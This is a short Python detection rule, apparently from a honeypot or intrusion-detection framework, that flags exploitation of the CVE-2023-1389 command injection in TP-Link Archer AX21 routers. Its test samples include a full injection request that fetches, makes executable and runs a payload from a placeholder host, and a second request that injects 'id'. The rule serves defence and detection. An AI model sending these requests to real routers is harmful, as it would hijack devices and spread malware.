from detection.rules.rule import Rule, Route, Extract, Sample


class Cve_2023_1389(Rule):

    cve = "CVE-2023-1389"
    description = "TP-Link Archer AX21 locale country command injection"
    tags = ('kev', 'iot', 'rce')
    routes = (
        Route('GET', prefix='/cgi-bin/luci/;stok=/locale',
              # Whole path as a last resort so odd payloads are still recorded
              extract=(Extract('query', 'country', regex=r'\$\((.*)\)'), Extract('path'))),
    )
    keywords = ('TP-Link', 'Archer AX21')
    samples = (
        Sample('GET', '/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=$(cd+%2Ftmp%3B'
                      '+wget+http%3A%2F%2F203.0.113.5%2Fshk%3B+chmod+777+shk%3B+.%2Fshk+tplink)',
               command='cd /tmp; wget http://203.0.113.5/shk; chmod 777 shk; ./shk tplink'),
        Sample('GET', '/cgi-bin/luci/;stok=/locale?form=country&operation=write&country=id',
               command='id'),
    )
